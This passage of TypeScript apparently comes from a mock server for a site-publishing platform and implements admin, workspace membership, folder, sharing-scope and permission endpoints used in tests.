    const input = JSON.parse(body || "{}"), stored = this.mainLinks.get(slug) ?? { revision: 0 };
    if (item === "bindings") {
      if (part && !stored.roles?.some(row => row.id === part)) fail(404, "Resource not found");
      return this.authorization(new Request(url, { method: request.method, headers: plain.headers, body: JSON.stringify({ ...input, resource: { type: "site", id: slug } }) }), url.searchParams, null, item, part);
    }
    if (input.expectedRevision !== stored.revision) fail(409, "Sharing settings changed; refresh before trying again.");
    this.mainLinks.set(slug, { ...stored, viewerAccess: input.viewerAccess === "inherit" ? undefined : input.viewerAccess, revision: stored.revision + 1 });
    return json({ url: "/s/" + slug, viewerAccess: { choice: input.viewerAccess, effective: input.viewerAccess === "inherit" ? "edit" : input.viewerAccess, source: "site" } });
  }
  private async administer(request: Request, url: URL, identity: Identity | undefined, area: string, id?: string, item?: string, part?: string) {
    if (item === "download" || item === "versions") return this.filesForAdmin(request, url, identity, id!, item);
    if (item && ["sharing", "main-sharing", "shares", "bindings"].includes(item)) return this.shareForAdmin(request, url, identity, id!, item, part);
    this.admit(request, identity);
    const query = url.searchParams, limit = Number(query.get("limit") ?? 50), offset = Number(query.get("offset") ?? 0);
    const live = [...this.sites.values()].filter(page => !page.deleted);
    const row = (account: Account) => ({ isAdmin: false, siteCount: 0, byteTotal: 0, ...account });
    if (area === "tenants") {
      const slug = query.get("slug")!.trim().toLowerCase();
      if (["init", "anonymous"].includes(slug) || !/^[a-z][a-z0-9-]{1,62}$/.test(slug)) fail(400, "Choose an unreserved slug of 2 to 63 letters, digits or hyphens beginning with a letter");
      return json({ slug, available: !this.workspaces.some(row => (row.slug ?? row.id) === slug) });
    }
    if (request.method === "GET") switch (area) {
      case "overview": return json({ runtime: this.runtime, recent: this.adminLog.slice(0, 20), overview: { users: this.accounts.length, disabledUsers: this.accounts.filter(row => row.disabledAt).length,
        sites: live.length, anonymousSites: live.filter(page => !page.owner).length, takenDownSites: 0, deletedSites: this.sites.size - live.length, byteTotal: 2048 } });
      case "log": return json({ entries: this.adminLog.filter(row => !query.get("target") || row.targetId === query.get("target")).slice(0, limit) });
      case "settings": return json({ settings: this.settings });
      case "tag-groups": return json({ groups: this.groups });
      case "preview-key": return json(this.previewKey);
      case "users": {
        const q = query.get("q")?.toLowerCase() ?? "", key = ({ storage: "byteTotal", sites: "siteCount" } as const)[query.get("sort") ?? ""] ?? "lastLoginAt";
        const found = this.accounts.map(row).filter(row => [row.email, row.displayName].some(text => (text ?? "").toLowerCase().includes(q)) && (!query.has("disabled") || row.disabledAt))
          .sort((a, b) => (b[key] ?? 0) - (a[key] ?? 0) || a.id.localeCompare(b.id));
        const users = found.slice(offset, offset + limit);
        return json({ users, total: users.length ? found.length : 0, limit, offset, quota: { sites: 0, bytes: 0 } });
      }
      case "artifacts": {
        const q = query.get("q")?.toLowerCase() ?? "", state = query.get("state") ?? "live";
        const found = [...this.sites.values()].filter(page => !page.purged).map(page => this.adminRow(page))
          .filter(row => (row.deletedAt !== null) === (state === "deleted") && (state !== "taken_down" || row.takenDownAt !== null)
            && (query.get("anonymous") !== "1" || !row.ownerId) && (!query.get("owner") || row.ownerId === query.get("owner"))
            && [row.title, row.slug, row.ownerEmail].some(text => text?.toLowerCase().includes(q)))
          .sort((a, b) => (b.updatedAt ?? 0) - (a.updatedAt ?? 0) || a.id.localeCompare(b.id));
        const sites = found.slice(offset, offset + limit);
        return json({ sites, total: sites.length ? found.length : 0, limit, offset });
      }
    }
    if (area === "artifacts") return this.administerArtifact(request, id!, item);
    if (request.method === "DELETE" && area === "tag-groups") {
      const name = query.get("name");
      if (!this.groups.some(row => row.name === name)) fail(404, "tag group not found");
      this.groups = this.groups.filter(row => row.name !== name);
      return json({ groups: this.groups });
    }
    if (["settings", "tag-groups", "preview-key", "maintenance"].includes(area)) return this.administerServer(area, await request.json());
    if (area !== "users" || request.method !== "PATCH") fail(404, "not found");
    const account = this.accounts.find(row => row.id === id), input = await request.json();
    if (item === "tenant") {
      const workspace = this.workspaces.find(row => row.id === input.tenantId && !row.disabledAt && row.id !== "anonymous");
      if (!account) fail(400, "Unknown account");
      if (!workspace) fail(400, "Select an enabled workspace for this account");
      const membershipAdded = !account.memberships.some(row => row.id === workspace.id);
      if (membershipAdded) account.memberships = [...account.memberships, { id: workspace.id, name: workspace.name }];
      account.tenantId = workspace.id;
      return json({ tenantId: workspace.id, membershipAdded });
    }
    if (!account) fail(400, "No such user");
    if (input.disabled && account.isAdmin) fail(400, "Remove the address from RESLOPE_ADMIN_EMAILS before disabling an administrator");
    if (input.disabled && !input.reason?.trim()) fail(400, "A reason is required");
    if (input.disabled === (account.disabledAt !== null)) fail(400, input.disabled ? "The account is already disabled" : "The account is not disabled");
    Object.assign(account, input.disabled ? { disabledAt: Date.now(), disabledReason: input.reason } : { disabledAt: null, disabledReason: null });
    this.record(input.disabled ? "user.disable" : "user.enable", account.id, input.reason ?? null);
    return json({ user: account });
  }

  /** Puts an account into a workspace. */
  join(account: Account, id: string, admin = false) {
    account.memberships = [...account.memberships.filter(row => row.id !== id), { id, name: this.workspaces.find(row => row.id === id)!.name }];
    if (admin) this.workspaceAdmins.add(id + " " + account.id);
    return account;
  }
  leave(account: Account, id: string) {
    account.memberships = account.memberships.filter(row => row.id !== id);
    this.workspaceAdmins.delete(id + " " + account.id);
  }
  private note(tenant: string, action: string, target_id: string, reason: string) {
    this.records.unshift({ tenant, actor_id: null, action, target_id, reason, created_at: Date.now() });
  }
  private membersOf(tenant: string): WorkspaceMember[] {
    return this.accounts.filter(row => row.memberships.some(({ id }) => id === tenant)).map(row => ({ user_id: row.id, role: this.workspaceAdmins.has(tenant + " " + row.id) ? "admin" : "member",
      display_name: row.displayName, email: row.email, disabled_at: row.disabledAt, is_default: row.tenantId === tenant,
      site_count: [...this.sites.values()].map(page => this.adminRow(page)).filter(page => page.ownerId === row.id && page.tenantId === tenant && page.deletedAt === null).length }));
  }
  /** The workspaces. A token of a person sees its own, and manages those that its powers and the person's role allow. */
  private async tenants(request: Request, url: URL, identity?: Identity, id?: string, item?: string) {
    const operator = request.headers.get("authorization") === "Bearer " + this.operatorToken || this.administers(identity), write = request.method !== "GET";
    const sites = [...this.sites.values()].map(page => this.adminRow(page));
    if (!id && !write) {
      const rows = this.workspaces.map(row => ({ slug: row.id, ...row }));
      if (operator) return json({ tenants: rows.map(row => ({ ...row, role: "platform-admin", defaultUserCount: this.accounts.filter(({ tenantId }) => tenantId === row.id).length,
        siteCount: sites.filter(page => page.tenantId === row.id && page.deletedAt === null).length })) });
      if (!identity) fail(401, "Sign in to list workspaces");
      return json({ tenants: rows.flatMap(row => this.membersOf(row.id).filter(({ email }) => email === identity.email).map(({ role }) => ({ ...row, role }))) });
    }
    if (!id) {
      this.admit(request, identity);
      const { slug, name, adminUserId } = await request.json(), manager = this.accounts.find(row => row.id === adminUserId);
      if (!manager || manager.disabledAt !== null) fail(400, "Select an active account to administer this workspace");
      if (this.workspaces.some(row => (row.slug ?? row.id) === slug)) fail(409, "A workspace already uses that slug");
      const created = { id: this.key("tenant_"), slug, name, disabledAt: null };
      this.workspaces.push(created);
      this.join(manager, created.id, true);
      return json({ id: created.id, slug }, 201);
    }
    this.admit(request, identity, id);
    const tenant = this.workspaces.find(row => row.id === id);
    if (!tenant) fail(404, "Tenant not found");
    if (id === "anonymous") fail(403, "The anonymous tenant has no editable membership");
    if (item === "sharing-defaults" || item === "viewer-access") {
      if (!identity) fail(401, "Please sign in first");
      if (tenant.disabledAt !== null && !this.administers(identity)) fail(403, "This account does not have the role", { code: "role_required", scope: "workspaces" });
      const input = write ? await request.json() : undefined;
      if (item === "viewer-access") {
        if (input?.viewerAccess === "inherit") this.workspaceViewers.delete(id);
        else if (input) this.workspaceViewers.set(id, input.viewerAccess);
        const choice = this.workspaceViewers.get(id);
        return json({ choice: choice ?? "inherit", effective: choice ?? this.viewersDefault, inherited: this.viewersDefault, source: choice ? "organization" : "installation" });
      }
      if (input) this.workspacePolicies.set(id, { audience: input.audience, comments: input.comments });
      const own = this.workspacePolicies.get(id), policy = own ?? this.sharingDefault;
      return json({ policy, tenantPolicy: policy, inherited: !own, configured: true });
    }
    if (!write && item === "artifacts") {
      const word = (url.searchParams.get("q") ?? "").toLowerCase(), offset = Number(url.searchParams.get("cursor") ?? 0);
      const found = sites.filter(page => page.tenantId === id && page.deletedAt === null && (page.title + "\n" + page.slug).toLowerCase().includes(word));
      return json({ artifacts: found.slice(offset, offset + 50).map(page => ({ id: page.id, slug: page.slug, title: page.title, owner_id: page.ownerId, taken_down_at: page.takenDownAt })), nextCursor: found.length > offset + 50 ? String(offset + 50) : null });
    }
    if (!write) return json(item ? { members: this.membersOf(id) } : { audit: this.records.filter(row => row.tenant === id).slice(0, 200).map(({ tenant: _, ...row }) => row),
      sites: sites.filter(page => page.tenantId === id).slice(0, 200).map(page => ({ id: page.id, slug: page.slug, title: page.title, owner_id: page.ownerId, deleted_at: page.deletedAt, taken_down_at: page.takenDownAt })) });
    const input = await request.json();
    if (!item) {
      if (input.disabled !== undefined) this.admit(request, identity);
      if (input.disabled && id === "init") fail(400, "Built-in workspaces must remain enabled");
      if (input.name !== undefined) tenant.name = input.name;
      if (input.disabled !== undefined) tenant.disabledAt = input.disabled ? Date.now() : null;
      this.note(id, "tenant.update", id, JSON.stringify(input));
      return json({ ok: true });
    }
    const { email, role } = input, add = email !== undefined, exact = add && this.features.includes("exact-account") ? input.userId : undefined;
    const account = this.accounts.find(row => add ? row.emailVerified && row.email?.toLowerCase() === email.trim().toLowerCase() && row.id === (exact ?? row.id) : row.id === input.userId);
    if (add && !account) fail(404, "No verified account matches that address" + (exact === undefined ? "" : " and ID"), { code: "user_not_found" });
    if (tenant.disabledAt !== null) fail(403, "Active tenant and account required");
    const members = this.membersOf(id), member = members.find(row => row.user_id === account?.id);
    if (add && member) fail(409, "This account is already a member. Change its role in the member list");
    if (!add && !member) fail(404, "This account is no longer a member. Add it again first");
    if (role && account!.disabledAt !== null) fail(403, "Active tenant and account required");
    if (member?.role === "admin" && role !== "admin" && account!.disabledAt === null && members.filter(row => row.role === "admin" && row.disabled_at === null).length < 2) fail(403, "Cannot remove the last active tenant administrator");
    if (role === null && member!.is_default) fail(403, "Change the default publishing workspace before removing this member");
    if (role === null && member!.site_count) fail(403, "Transfer owned sites before removing this member");
    this.leave(account!, id);
    if (role) this.join(account!, id, role === "admin");
    this.note(id, "tenant.member.change", account!.id, role ?? "removed");
    return json({ ok: true, ...this.features.includes("exact-account") && { userId: account!.id } });
  }

  private administerServer(area: string, input: { values: Record<string, string | number | null>; name: string; label?: string; revision: string; task: string; dryRun?: boolean }) {
    if (area === "tag-groups") {
      // The server overwrites the label of a group that exists.
      const group = { name: input.name, label: input.label ?? input.name[0].toUpperCase() + input.name.slice(1) }, at = this.groups.findIndex(row => row.name === input.name);
      this.groups = at < 0 ? [...this.groups, group] : this.groups.with(at, group);
      return json({ group, groups: this.groups });
    }
    if (area === "preview-key") {
      if (input.revision !== this.previewKey.revision) fail(409, "Preview key changed; refresh before rotating again");
      return json(this.previewKey = { revision: this.key("pkey_"), updatedAt: Date.now() });
    }
    if (area === "maintenance") {
      this.asked.push(input);
      return json({ task: input.task, result: this.maintenance[input.task]?.shift() ?? {} });
    }
    const changed: string[] = [];
    const next = this.settings.map(row => {
      if (!Object.hasOwn(input.values, row.key)) return row;
      const value = input.values[row.key];
      if (value === null || value === "") {
        if (row.updatedAt === null) return row;
        changed.push(row.key);
        return { ...row, value: row.envValue, source: "environment" as const, updatedAt: null };
      }
      if (row.kind === "int" && !(Number(value) <= 3650)) fail(400, `${row.key}: expected a whole number between 0 and 3650`);
      const saved = row.kind === "int" ? Number(value) : value === "," ? "" : value;
      if (row.source === "console" && row.value === saved) return row;
      changed.push(row.key);
      return { ...row, value: saved, source: "console" as const, updatedAt: Date.now() };
    });
    this.settings = next;
    return json({ settings: next, changed });
  }

  private async administerArtifact(request: Request, slug: string, item?: string) {
    const page = this.sites.get(slug), input = await request.json(), row = page && this.adminRow(page);
    const reason: string | null = input.reason?.trim() || null;
    const saved = (action: string, change: Partial<AdminArtifact>) => {
      page!.admin = { ...page!.admin, ...change, updatedAt: Date.now() };
      page!.deleted = this.adminRow(page!).deletedAt !== null;
      this.record("site." + action, row!.id, reason);
      return json({ site: this.adminRow(page!) });
    };
    if (item === "owner") {
      if (!row || row.deletedAt !== null) fail(404, "site not found");
      if (row.ownerId) fail(409, "This site already has an owner", { code: "already_owned" });
      const owner = this.accounts.find(row => row.emailVerified && row.email?.toLowerCase() === input.email.toLowerCase() && (!this.features.includes("exact-account") || row.id === (input.userId ?? row.id)));
      if (!owner || owner.disabledAt !== null) fail(404, "An active account with this verified email must sign in first", { code: "user_not_found" });
      const tenantId = row.tenantId === "anonymous" ? "init" : row.tenantId;
      if (!owner.memberships.some(member => member.id === tenantId)) fail(403, "The new owner must be an active member of the destination tenant");
      page!.owner = owner.id;
      page!.admin = { ...page!.admin, tenantId, updatedAt: Date.now() };
      this.record("site.assign_owner", row.id, "Assigned owner: " + owner.id);
      return json({ ok: true, ownerId: owner.id });
    }
    if (input.deleted === false) {
      if (!row || row.deletedAt === null) fail(400, "The site is not deleted");
      if (page!.purged) fail(400, "The site's files were purged after the retention window; it cannot be restored");
      return saved("undelete", { deletedAt: null });
    }
    if (!row || row.deletedAt !== null) fail(400, "No such site");
    if (input.takenDown === false) {
      if (row.takenDownAt === null) fail(400, "The site is not taken down");
      return saved("restore", { takenDownAt: null, takenDownReason: null });
    }
    if (!reason) fail(400, "A reason is required");
    if (request.method === "DELETE") return saved("delete", { deletedAt: Date.now() });
    if (row.takenDownAt !== null) fail(400, "The site is already taken down");
    return saved("take_down", { takenDownAt: Date.now(), takenDownReason: reason });
  }

  /** Folders and pins, with the limits and the silence of src/lib/catalog/filing.ts. */
  private async personal(request: Request, owner: string, area: string, id = "") {
    const state = this.filing.get(owner) ?? { folders: [], assign: {} }, { folders, assign } = state, command = request.method + " " + area;
    this.filing.set(owner, state);
    const live = (slug: string) => { const page = this.sites.get(slug); return page && !page.deleted ? page : undefined; };
    const input = async () => request.json();
    const name = (value: string) => value.trim().replace(/\s+/g, " ").slice(0, 40) || fail(400, "A folder name cannot be empty");
    const known = (folderId: string) => folders.find(row => row.id === folderId) ?? fail(404, "Folder not found");
    const withTags = this.features.includes("folder-tags");
    const add = (title: string, tags: string[] = []) => {
      const folder: Folder = { id: this.key("fld_"), name: title, createdAt: 1, ...withTags && { tags } };
      if (folders.length < 50) folders.push(folder);
      return folders.includes(folder) ? folder : undefined;
    };
    if (area === "pins") {
      const pins = this.pins.get(owner) ?? [], others = pins.filter(slug => slug !== id);
      if (request.method === "GET") return json({ slugs: pins.filter(live) });
      if (request.method === "PUT" && !live(id)) fail(404, "Site not found");
      this.pins.set(owner, request.method === "PUT" ? [id, ...others] : others);
      return json({ pinned: request.method === "PUT", slug: id });
    }
    if (area === "sharing") return this.sharing(request, owner, id, state);
    switch (command) {
      case "GET folders": return json({ folders, assign: Object.fromEntries(Object.entries(assign).filter(([slug]) => live(slug))) });
      case "POST folders": {
        if (id !== "import") return json({ folder: add(name((await input()).name)) ?? fail(400, "At most 50 folders") }, 201);
        const file = await input(), places = new Map<string, string>(), report = { foldersCreated: 0, sitesFiled: 0 };
        for (const row of file.folders) {
          const old = folders.find(folder => folder.name.toLowerCase() === row.name.toLowerCase()), folder = old ?? add(name(row.name), row.tags);
          if (folder) places.set(row.id, folder.id);
          if (folder && !old) report.foldersCreated++;
        }
        for (const [slug, from] of Object.entries<string>(file.assign).slice(0, 500)) {
          const folder = places.get(from);
          if (!folder || this.scopes.get(folder)?.enabled || assign[slug] || live(slug)?.owner !== owner) continue;
          assign[slug] = folder;
          report.sitesFiled++;
        }
        return json({ folders, assign, report });
      }
      case "PUT folders": {
        const { slug, folderId } = await input();
        if (!live(slug)) fail(404, "site not found");
        if ([folderId, assign[slug]].some(id => this.scopes.get(id)?.enabled)) fail(409, "Review sharing changes before moving or deleting this folder");
        if (folderId === null) delete assign[slug]; else assign[slug] = known(folderId).id;
        return json({ ok: true, slug, folderId });
      }
      case "PATCH folders": {
        const row = known(id), body = await input();
        if (body.name !== undefined || !withTags) row.name = name(body.name ?? "");
        if (withTags && body.tags) row.tags = [...new Set<string>(body.tags)].sort();
        return json({ ok: true, ...withTags && { folder: row } });
      }
      case "DELETE folders":
        known(id);
        if (this.scopes.get(id)?.enabled) fail(409, "Review sharing changes before moving or deleting this folder");
        folders.splice(folders.findIndex(row => row.id === id), 1);
        for (const slug of Object.keys(assign)) if (assign[slug] === id) delete assign[slug];
        return json({ deleted: true, id });
    }
    return fail(404, "not found");
  }

  /** As in src/lib/sharing/scopes.ts: a preview, and with its confirmation the change. */
  private async sharing(request: Request, owner: string, area: string, { folders, assign }: { folders: Folder[]; assign: Record<string, string> }) {
    const live = (slug: string) => { const page = this.sites.get(slug); return page && !page.deleted ? page : undefined; }, query = new URL(request.url).searchParams;
    const known = (id: string | null) => { if (id !== null && !folders.some(row => row.id === id)) fail(404, "Folder not found"); };
    const policy = ({ audience, comments }: Policy) => ({ audience, comments }), stateOf = (slug: string) => this.followed.get(slug) ?? { ...this.sharingDefault, source: "default" };
    const origin = (source: string) => ["manual", "default"].includes(source) ? { source, sourceName: null } : source ? { source: "folder", sourceName: folders.find(row => row.id === source)?.name ?? null } : { source: "all", sourceName: null };
    const revision = (scope?: { revision?: number }) => scope ? scope.revision ?? 1 : 0;
    const follows = (folder: string | null | undefined, without?: string) => {
      const source = [folder, ""].find(id => id != null && id !== without && this.scopes.get(id)?.enabled);
      return source === undefined ? { ...this.sharingDefault, source: "default" } : { ...policy(this.scopes.get(source)!), source };
    };
    const impact = (slug: string, next: Policy & { source: string }) => ({ slug, title: live(slug)!.title, tenantName: "Design", before: policy(stateOf(slug)), after: policy(next), ...origin(next.source) });
    const mine = (folder: string | null) => [...this.sites.values()].filter(page => live(page.slug) && page.owner === owner && (folder === null || assign[page.slug] === folder)).map(page => page.slug);
    const others = (folder: string | null) => folder === null ? 0 : Object.keys(assign).filter(slug => assign[slug] === folder && live(slug)?.owner !== owner).length;
    if (area === "summary") {
      const slugs = query.getAll("slug").slice(0, 100).filter(slug => live(slug)?.owner === owner);
      return json({ states: Object.fromEntries(slugs.map(slug => [slug, { policy: policy(stateOf(slug)), ...origin(stateOf(slug).source) }])),
        sharedFolders: [...this.scopes].filter(([id, scope]) => id && scope.enabled).map(([id]) => id), allShared: !!this.scopes.get("")?.enabled });
    }
    if (area === "preferences") {
      const input = request.method === "PUT" ? await request.json() : undefined, id: string | null = input?.tenantId ?? query.get("tenantId");
      if (!id) return input ? fail(400, "Invalid request") : json({ defaultTenant: this.home, tenants: this.memberOf });
      if (!this.memberOf.some(row => row.id === id)) fail(404, "Tenant not found");
      if (input?.policy) this.ownDefaults.set(id, policy(input.policy)); else if (input) this.ownDefaults.delete(id);
      const own = this.ownDefaults.get(id);
      return json({ policy: own ?? this.sharingDefault, tenantPolicy: this.sharingDefault, inherited: !own, configured: true });
    }
    if (area === "batch") return this.batch(await request.json(), owner);
    if (request.method === "GET") {
      const folderId = query.get("folderId"), scope = this.scopes.get(folderId ?? ""), slugs = mine(folderId), from = (test: (source: string) => boolean) => slugs.filter(slug => test(stateOf(slug).source)).length;
      known(folderId);
      return json({ canSelectOrganization: this.organization, enabled: !!scope?.enabled, revision: revision(scope), policy: scope ? policy(scope) : { audience: this.organization ? "tenant" : "private", comments: true }, url: scope?.enabled ? "/c/" + scope.token : null,
        name: folders.find(row => row.id === folderId)?.name ?? "My entire collection", folderId, eligible: slugs.length, following: from(source => source === (folderId ?? "")), custom: from(source => source === "manual"),
        folders: from(source => origin(source).source === "folder"), excluded: others(folderId) });
    }
    const input = await request.json(), { folderId, confirmation } = input, key = folderId ?? "", stored = this.scopes.get(key);
    known(folderId);
    const changes = new Map<string, Policy & { source: string }>(), slugs: string[] = area === "move" ? input.slugs : mine(folderId);
    const terms = input.policy ?? stored ?? { audience: "tenant", comments: true };
    for (const slug of slugs) {
      if (!live(slug)) fail(404, "Document not found");
      const { source } = stateOf(slug);
      if (area === "move") {
        const next = follows(folderId);
        if (live(slug)!.owner === owner && (assign[slug] ?? null) !== folderId && [next.source, source].some(from => origin(from).source === "folder")) changes.set(slug, next);
      } else if (input.enabled && folderId === null && origin(follows(assign[slug]).source).source === "folder") continue;
      else if (input.enabled && !stored?.enabled || source === key) changes.set(slug, input.enabled ? { ...terms, source: key } : follows(assign[slug], key));
    }
    const items = [...changes].map(([slug, next]) => impact(slug, next)), excluded = area === "move" ? slugs.filter(slug => live(slug)!.owner !== owner).length : others(folderId);
    const preview = { items, excluded, unchanged: slugs.length - items.length - (area === "move" ? excluded : 0), confirmation: JSON.stringify([input.policy, input.enabled, input.deleteFolder, slugs.map(slug => live(slug)!.title), slugs, assign, stored, items]) };
    if (!confirmation) return json({ ...preview, requiresConfirmation: false, ...area === "scopes" && { scope: { enabled: !!stored?.enabled, revision: revision(stored) } } });
    if (confirmation !== preview.confirmation) fail(409, "Sharing changed; review the updated impact before confirming");
    for (const [slug, next] of changes) this.followed.set(slug, next);
    if (area === "move") for (const slug of slugs) if (folderId === null) delete assign[slug]; else assign[slug] = folderId;
    if (area === "scopes") this.scopes.set(key, { ...policy(terms), enabled: input.enabled, revision: revision(stored) + 1, token: stored?.enabled ? stored.token : this.key("tok_") });
    if (input.deleteFolder) {
      folders.splice(folders.findIndex(row => row.id === folderId), 1);
      for (const slug of Object.keys(assign)) if (assign[slug] === folderId) delete assign[slug];
    }
    return json({ ...preview, applied: true });
  }

  /** As in src/lib/sharing/bulk.ts and the schema in src/lib/application/account/sharing-batch.ts. */
  private batch({ slugs, changes, confirmation }: { slugs: string[]; changes: { audience?: string; comments?: boolean; listInDiscover?: boolean }; confirmation?: string }, owner: string) {
    const { audience, comments, listInDiscover } = changes;
    if (!slugs.length || slugs.length > 12 || slugs.some(slug => !slug) || new Set(slugs).size !== slugs.length || audience !== undefined && !["private", "tenant", "login", "anyone"].includes(audience)
      || listInDiscover !== undefined && audience !== "anyone") fail(400, "Invalid request");
    const items = [...slugs].sort().map(slug => {
      const page = this.sites.get(slug);
      if (!page || page.deleted) return fail(404, "Site not found");
      if (page.owner !== owner) fail(403, "You cannot manage sharing for this site");
      const { source, ...policy } = this.followed.get(slug) ?? { ...this.sharingDefault, source: "default" }, folder = !["manual", "default", ""].includes(source);
      const after = { audience: audience === "anyone" && (listInDiscover ?? policy.audience === "public") ? "public" : audience ?? policy.audience, comments: comments ?? policy.comments };
      return { slug, title: page.title, policy, source: folder ? "folder" : source || "all", sourceName: folder ? "Atlases" : null, after, changed: after.audience !== policy.audience || after.comments !== policy.comments };
    });
    if (audience === "tenant" && !this.organization) fail(400, "Organization access is unavailable for the selected sites");
    const preview = { items, canSelectOrganization: this.organization, confirmation: JSON.stringify([changes, items]) };
    if (!confirmation) return json(preview);
    if (confirmation !== preview.confirmation) fail(409, "Sharing settings changed. Refresh before applying your changes.");
    for (const { slug, after, changed } of items) if (changed) this.followed.set(slug, { ...after, source: "manual" });
    return json({ ...preview, applied: true });
  }

  private isOperator(request: Request) { return request.headers.get("authorization") === "Bearer " + this.operatorToken; }
  /** Those that count for this person. A role without a `user` is for whoever asks. */
  private rolesOf(slug: string, who: string | null) { return (this.mainLinks.get(slug)?.roles ?? []).filter(({ user }) => !user || user === who); }
  private can(page: Page, owner: string | null, operator = false) {
    const roles = this.rolesOf(page.slug, owner), mine = page.owner !== null && page.owner === owner, all = operator || mine, admin = all || roles.some(({ role }) => role === "admin");
    const manages = admin || roles.some(({ role }) => role === "editor"), write = manages && (operator || !this.takenDown.has(page.slug));
    return { manages, permissions: { canEditContent: write, canManageSharing: write, canManageGrants: write, canManageAdmins: write && all, canReadAudit: admin, canReadSource: manages, canDelete: write && all } };
  }
  /** As in src/lib/application/main-sharing.ts, and what `access explain` reads. */
  private async mainLink(request: Request, page: Page, owner: string | null, action: string, canEdit: boolean, link?: Link) {
    const { slug } = page, stored = this.mainLinks.get(slug) ?? { revision: 0 }, operator = this.isOperator(request), { manages, permissions } = this.can(page, owner, operator);
    if (action === "permissions") return json({ permissions });
    const terms = this.followed.get(slug) ?? { ...this.sharingDefault, source: "default" };
    const policy = ({ audience, comments }: Policy) => ({ audience, comments });
    const origin = (source: string) => ["manual", "default"].includes(source) ? { source, sourceId: null, sourceName: null } : { source: source ? "folder" : "all", sourceId: source || "all", sourceName: source ? "Atlases" : null };
    if (action === "comments") {
      const query = new URL(request.url).searchParams, shareId = query.get("shareId"), member = manages && owner !== null;
      // As in src/lib/comments/access.ts: a link counts only with its token and ID, and the operator token opens no discussion that is not public.
      const own = page.owner !== null && page.owner === owner ? this.shares.find(row => row.id === shareId && row.slug === slug && !row.revoked) : undefined, through = own ?? link;
      const open = shareId ? through?.id === shareId && (!through.versionId || through.versionId === query.get("versionId"))
        : member || query.get("versionId") === current(page).id && (["public", "anyone"].includes(terms.audience) || owner !== null && terms.audience !== "private");
      if (!open) fail(404, "Artifact not found");
      const comments = shareId ? through!.mode !== "view" : member || terms.comments;
      return json({ canRead: comments, canCreate: owner !== null && comments, canResolveAny: canEdit, canModerate: member, canAggregate: canEdit });
    }
    if (action === "sharing") return this.panel(new URL(request.url).searchParams, page, owner, operator, terms.audience);
    if (!manages) fail(403, "You do not have permission to perform this action on this report");
    const follow = this.followable.get(slug) ?? { ...this.sharingDefault, source: "default" };
    const state = () => { const now = this.followed.get(slug) ?? terms; return { policy: policy(now), ...origin(now.source), pending: false, revision: stored.revision, passcode: stored.passcode ?? null }; };
    if (request.method === "GET") return json({ ...state(), viewerAccess: { choice: stored.viewerAccess ?? "inherit", effective: stored.viewerAccess ?? "edit" }, organization: { name: "Design", canSelect: this.home?.id !== "init" }, follow: page.owner ? { policy: policy(follow), ...origin(follow.source) } : null,
      links: this.shares.filter(link => link.slug === slug && !link.revoked).length, members: stored.roles?.length ?? 0, canStop: permissions.canManageAdmins });
    const { action: change, expectedRevision, expectedFollow, policy: wanted } = await request.json();
    if (this.takenDown.has(slug) && !operator) fail(403, "This site has been taken down by an administrator");
    if (change === "stop" && !permissions.canManageAdmins) fail(403, "You do not have permission to perform this action on this report");
    if (expectedFollow && !this.features.includes("sharing-confirmation")) fail(400, "Invalid request");
    if (expectedRevision !== undefined && expectedRevision !== stored.revision || expectedFollow && JSON.stringify([policy(follow), origin(follow.source).source, origin(follow.source).sourceId]) !== JSON.stringify([policy(expectedFollow.policy), expectedFollow.source, expectedFollow.sourceId]))
      fail(409, "Sharing settings changed; refresh before trying again.");
    if (change === "reset-passcode" && terms.audience !== "passcode") fail(409, "This link does not need a passcode");
    if (change === "stop") {
      for (const link of this.shares) if (link.slug === slug) link.revoked = true;
      stored.roles = [];
    }
    if (change !== "reset-passcode") this.followed.set(slug, change === "follow" ? follow : change === "stop" ? { audience: "private", comments: false, source: "manual" } : { ...wanted, source: "manual" });
    if (this.followed.get(slug)?.audience !== "passcode") delete stored.passcode;
    else if (change === "reset-passcode" || !stored.passcode) stored.passcode = "QX7K" + String(22 + stored.revision);
    stored.revision++;
    this.mainLinks.set(slug, stored);
    return json(state());
  }

  private binding({ id = "", subject_type: type, role, user, tenant = "ws_design", revision = 1, createdAt = 86_400_000, updatedAt = createdAt }: FakeRole) {
    return { id, subject: type === "everyone" ? { type } : { type, id: user ?? tenant }, subjectName: type === "tenant" ? "Design" : null, roleId: role === "admin" ? "site-admin" : role, revision, createdAt, updatedAt };
  }
  /** As in src/lib/application/account/share-panel.ts, with pages of two. */
  private panel(query: URLSearchParams, page: Page, owner: string | null, operator: boolean, audience: string) {
    const { permissions } = this.can(page, owner, operator), roles = this.mainLinks.get(page.slug)?.roles ?? [], manages = permissions.canManageGrants && page.owner !== null, reads = manages || this.rolesOf(page.slug, owner).length > 0 && owner !== null || page.owner !== null && page.owner === owner;
    const person = (id: string) => { const row = this.people.find(row => row.id === id); return { id, name: row?.name ?? null, email: manages && row?.confirmed !== false ? row?.email ?? id.replace(/^account_/, "") : null }; };
    // As there, the server names nothing for a guest or a disabled person, though a role for everyone still lets a guest read.
    const access = (id: string) => this.people.find(row => row.id === id)?.gone ? { inheritedRole: null, opensMainLink: false } : ({ inheritedRole: id === page.owner ? "owner" : roles.find(row => row.subject_type !== "user")?.role ?? null, opensMainLink: !["private", "passcode"].includes(audience) });
    const q = query.get("q")?.toLowerCase(), offset = Number(query.get("cursor") ?? 0);
    if (q !== undefined) return json({ members: !manages || owner === null ? [] : this.people.filter(row => !row.gone && [row.name, row.confirmed === false ? undefined : row.email].some(word => word?.toLowerCase().startsWith(q))).slice(0, 10).map(({ id }) => ({ person: person(id), binding: null, access: access(id) })) });
    const shown = reads ? roles : [];
    return json({ siteId: page.slug, viewerId: owner, owner: reads && page.owner ? person(page.owner) : null, audience, canManageSharing: permissions.canManageSharing, canManageMembers: manages, canManageAdmins: permissions.canManageAdmins, bindingCount: shown.length, nextCursor: shown.length > offset + 2 ? String(offset + 2) : null,
      bindings: shown.slice(offset, offset + 2).map(row => ({ ...this.binding(row), person: row.user ? person(row.user) : null, access: row.user ? access(row.user) : null })) });
  }
  /** As in src/lib/authorization.ts, with pages of two. */
  private async authorization(request: Request, query: URLSearchParams, owner: string | null, area: string, id?: string) {
    const operator = this.isOperator(request), offset = Number(query.get("cursor") ?? 0), q = query.get("q")?.toLowerCase() ?? "";
    const paged = <T>(rows: T[]) => ({ rows: rows.slice(offset, offset + 2), nextCursor: rows.length > offset + 2 ? String(offset + 2) : null });
    if (area === "resources") {
      if (owner === null && !operator) fail(401, "Please sign in first");
